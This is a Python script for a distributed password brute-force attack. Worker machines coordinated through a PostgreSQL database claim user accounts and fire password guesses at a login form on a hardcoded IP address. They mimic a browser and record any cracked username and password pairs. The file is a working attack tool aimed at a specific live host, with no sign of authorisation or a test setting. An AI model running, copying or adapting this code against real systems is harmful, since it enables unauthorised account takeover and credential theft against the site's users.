#!/usr/bin/env python3
"""
Distributed API Brute Force Worker
Runs on remote machines, connects to central PostgreSQL.
Claims users for work via is_working_on, resumable if failed.
"""

import asyncio
import aiohttp
import psycopg2
import psycopg2.pool
import argparse
import sys
from datetime import datetime
from urllib.parse import urlencode
from dataclasses import dataclass
from typing import Optional, List
import signal
import os
import socket

# Configuration from environment or arguments
@dataclass
class Config:
    db_host: str
    db_port: int
    db_name: str
    db_user: str
    db_password: str
    worker_id: str
    target_url: str = "http://45.32.120.75/index.php"
    concurrent_requests: int = 50
    batch_size: int = 5000
    request_timeout: int = 10
    delay_between_requests: float = 0.1
    heartbeat_interval: int = 30

class DatabaseCoordinator:
    def __init__(self, config: Config):
        self.conn_pool = psycopg2.pool.ThreadedConnectionPool(
            1, 10,
            host=config.db_host,
            port=config.db_port,
            database=config.db_name,
            user=config.db_user,
            password=config.db_password
        )
        self.worker_id = config.worker_id

    def claim_user(self):
        """Claim a user for work via database function. Returns (user_id, username, password_hashed) or None."""
        conn = self.conn_pool.getconn()
        try:
            cur = conn.cursor()
            cur.execute("SELECT * FROM claim_user_for_work(%s, 'api')", (self.worker_id,))
            result = cur.fetchone()
            conn.commit()
            if result and result[0]:
                return result[0], result[1], result[2]
            return None
        finally:
            self.conn_pool.putconn(conn)

    def release_user(self, user_id: int):
        """Release a user from work (done or switching)."""
        conn = self.conn_pool.getconn()
        try:
            cur = conn.cursor()
            cur.execute("SELECT release_user_work(%s, %s)", (user_id, self.worker_id))
            conn.commit()
        finally:
            self.conn_pool.putconn(conn)

    def update_heartbeat(self, user_id: int):
        """Update work heartbeat to keep claim alive."""
        conn = self.conn_pool.getconn()
        try:
            cur = conn.cursor()
            cur.execute("SELECT update_work_heartbeat(%s, %s)", (user_id, self.worker_id))
            conn.commit()
        finally:
            self.conn_pool.putconn(conn)

    def get_unattempted_passwords(self, user_id: int, batch_size: int = 1000) -> List[str]:
        """Get next batch of passwords for this user."""
        conn = self.conn_pool.getconn()
        try:
            cur = conn.cursor()
            cur.execute("SELECT * FROM get_next_password_batch(%s, %s)", (user_id, batch_size))
            passwords = [row[0] for row in cur.fetchall()]
            conn.commit()
            return passwords
        finally:
            self.conn_pool.putconn(conn)

    def record_attempt(self, user_id: int, password: str, success: bool,
                      http_status: int, response_text: str):
        """Record a password attempt."""
        conn = self.conn_pool.getconn()
        try:
            cur = conn.cursor()
            cur.execute("SELECT record_attempt(%s, %s, %s, 'api', %s, %s, %s)",
                       (user_id, password, self.worker_id, success, http_status, response_text[:1000]))
            result = cur.fetchone()[0]
            conn.commit()
            return result
        finally:
            self.conn_pool.putconn(conn)

    def check_if_cracked(self, user_id: int) -> bool:
        """Check if user was cracked by another worker."""
        conn = self.conn_pool.getconn()
        try:
            cur = conn.cursor()
            cur.execute("SELECT cracked FROM users WHERE id = %s", (user_id,))
            result = cur.fetchone()
            return result[0] if result else False
        finally:
            self.conn_pool.putconn(conn)

class APIBruteForcer:
    def __init__(self, config: Config):
        self.config = config
        self.db = DatabaseCoordinator(config)
        self.session: Optional[aiohttp.ClientSession] = None
        self.running = True
        self.successful_cracks = 0
        self.heartbeat_task: Optional[asyncio.Task] = None

        # Base headers from curl
        self.headers = {
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'Accept-Language': 'en-US,en;q=0.9',
            'Cache-Control': 'max-age=0',
            'Connection': 'keep-alive',
            'Content-Type': 'application/x-www-form-urlencoded',
            'Origin': 'http://45.32.120.75',
            'Referer': 'http://45.32.120.75/index.php',
            'Upgrade-Insecure-Requests': '1',
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36'
        }

    async def init_session(self):
        timeout = aiohttp.ClientTimeout(total=self.config.request_timeout)
        connector = aiohttp.TCPConnector(limit=self.config.concurrent_requests * 2)
        self.session = aiohttp.ClientSession(connector=connector, timeout=timeout)

    async def close(self):
        if self.session:
            await self.session.close()
        if self.heartbeat_task:
            self.heartbeat_task.cancel()

    async def start_heartbeat(self, user_id: int):
        """Periodic heartbeat to keep work claim alive."""
        async def heartbeat_loop():
            while self.running:
                await asyncio.sleep(self.config.heartbeat_interval)
                self.db.update_heartbeat(user_id)

        self.heartbeat_task = asyncio.create_task(heartbeat_loop())

    async def attempt_login(self, username: str, password: str, user_id: int) -> bool:
        data = {
            'email_signin': username,
            'password_signin': password,
            'login': ''
        }

        try:
            async with self.session.post(
                self.config.target_url,
                headers=self.headers,
                data=urlencode(data),
                ssl=False
            ) as response:
                text = await response.text()
                success = self.check_success(text, response.status)

                # Record attempt in database
                is_cracked = self.db.record_attempt(user_id, password, success, response.status, text)

                if is_cracked:
                    self.successful_cracks += 1
                    print(f"[+] CRACKED: {username}:{password} (worker: {self.config.worker_id})")
                    return True

                return False

        except Exception as e:
            # Log failure but don't crash
            self.db.record_attempt(user_id, password, False, 0, str(e)[:500])
            return False

    def check_success(self, response_text: str, status_code: int) -> bool:
        # Success indicators (adjust based on actual response)
        error_indicators = ['Invalid', 'incorrect', 'failed', 'error', 'wrong']
        return status_code == 200 and not any(ind in response_text.lower() for ind in error_indicators)

    async def attack_user(self, user_id: int, username: str, password_hashed: str):
        print(f"[*] Claimed user: {username} (ID: {user_id}, worker: {self.config.worker_id})")

        # Start heartbeat loop
        await self.start_heartbeat(user_id)

        try:
            while self.running:
                # Check if cracked by another worker
                if self.db.check_if_cracked(user_id):
                    print(f"[+] User {username} was cracked by another worker!")
                    return

                # Get batch of unattempted passwords
                passwords = self.db.get_unattempted_passwords(user_id, self.config.batch_size)

                if not passwords:
                    print(f"[-] No more passwords to try for {username}")
                    break

                print(f"[*] Trying {len(passwords)} passwords for {username}...")

                # Create tasks for parallel requests (limited to concurrent_requests)
                for pwd in passwords[:self.config.concurrent_requests]:
                    result = await self.attempt_login(username, pwd, user_id)
                    if result:  # Cracked!
                        return

                # Small delay to avoid overwhelming target
                await asyncio.sleep(self.config.delay_between_requests)

            print(f"[✗] Finished {username} (not cracked)")

        finally:
            # Stop heartbeat
            if self.heartbeat_task:
                self.heartbeat_task.cancel()
                self.heartbeat_task = None

    async def run(self):
        await self.init_session()

        try:
            while self.running:
                # Claim a user for work
                result = self.db.claim_user()
                if not result:
                    print("[+] No more users available. All cracked or in progress.")
                    # Wait before checking again
                    await asyncio.sleep(10)
                    continue

                user_id, username, password_hashed = result

                try:
                    # Attack the claimed user
                    await self.attack_user(user_id, username, password_hashed)
                finally:
                    # Always release the user (done or error)
                    self.db.release_user(user_id)

                print(f"[*] Total cracks so far: {self.successful_cracks}")

        except KeyboardInterrupt:
            print("\n[!] Shutting down gracefully...")
        finally:
            await self.close()

def signal_handler(signum, frame):
    print(f"\n[!] Received signal {signum}, shutting down...")
    sys.exit(0)

async def main():
    parser = argparse.ArgumentParser(description="Distributed API Brute Force Worker")
    parser.add_argument('--db-host', required=True, help='PostgreSQL host')
    parser.add_argument('--db-port', type=int, default=5432)
    parser.add_argument('--db-name', default='brute_force_db')
    parser.add_argument('--db-user', default='bf_admin')
    parser.add_argument('--db-password', required=True, help='PostgreSQL password')
    parser.add_argument('--worker-id', default=None, help='Unique worker identifier')
    parser.add_argument('--concurrent', type=int, default=50, help='Concurrent requests')
    parser.add_argument('--batch-size', type=int, default=5000, help='Password batch size')
    parser.add_argument('--timeout', type=int, default=10, help='Request timeout in seconds')

    args = parser.parse_args()

    if not args.worker_id:
        args.worker_id = f"api_worker_{socket.gethostname()}_{os.getpid()}"

    config = Config(
        db_host=args.db_host,
        db_port=args.db_port,
        db_name=args.db_name,
        db_user=args.db_user,
        db_password=args.db_password,
        worker_id=args.worker_id,
        concurrent_requests=args.concurrent,
        batch_size=args.batch_size,
        request_timeout=args.timeout
    )

    signal.signal(signal.SIGINT, signal_handler)
    signal.signal(signal.SIGTERM, signal_handler)

    print(f"[*] Starting worker: {args.worker_id}")
    print(f"[*] Connecting to database: {args.db_host}:{args.db_port}/{args.db_name}")

    forcer = APIBruteForcer(config)
    await forcer.run()

if __name__ == "__main__":
    asyncio.run(main())
